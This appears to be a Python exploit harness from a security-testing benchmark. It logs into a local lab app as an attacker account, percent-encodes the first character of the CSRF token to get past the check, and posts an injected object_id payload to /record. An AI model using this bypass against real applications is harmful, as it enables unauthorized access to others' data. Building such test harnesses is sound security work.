import http.client
import os
from http.cookies import SimpleCookie
from urllib.parse import urlencode

payload = os.environ["BUGHUNTER_PAYLOAD"]
connection = http.client.HTTPConnection("app", 8080, timeout=5)
connection.request("POST", "/login", body=urlencode({"username": os.environ["BUGHUNTER_ATTACKER_USERNAME"], "password": os.environ["BUGHUNTER_ATTACKER_PASSWORD"]}), headers={"Content-Type": "application/x-www-form-urlencoded"})
login = connection.getresponse()
login.read()
sid = SimpleCookie(login.getheader("Set-Cookie"))["sid"].value
connection.request("GET", "/whoami", headers={"Cookie": "sid=" + sid})
identity = connection.getresponse()
csrf = identity.read().decode("utf-8").splitlines()[1]
encoded_csrf = "%" + format(ord(csrf[0]), "02X") + csrf[1:]
body = "object_id=" + payload + "&csrf=" + encoded_csrf
connection.request("POST", "/record", body=body, headers={"Content-Type": "application/x-www-form-urlencoded", "Cookie": "sid=" + sid})
response = connection.getresponse()
print(response.read().decode("utf-8"), end="")
connection.close()
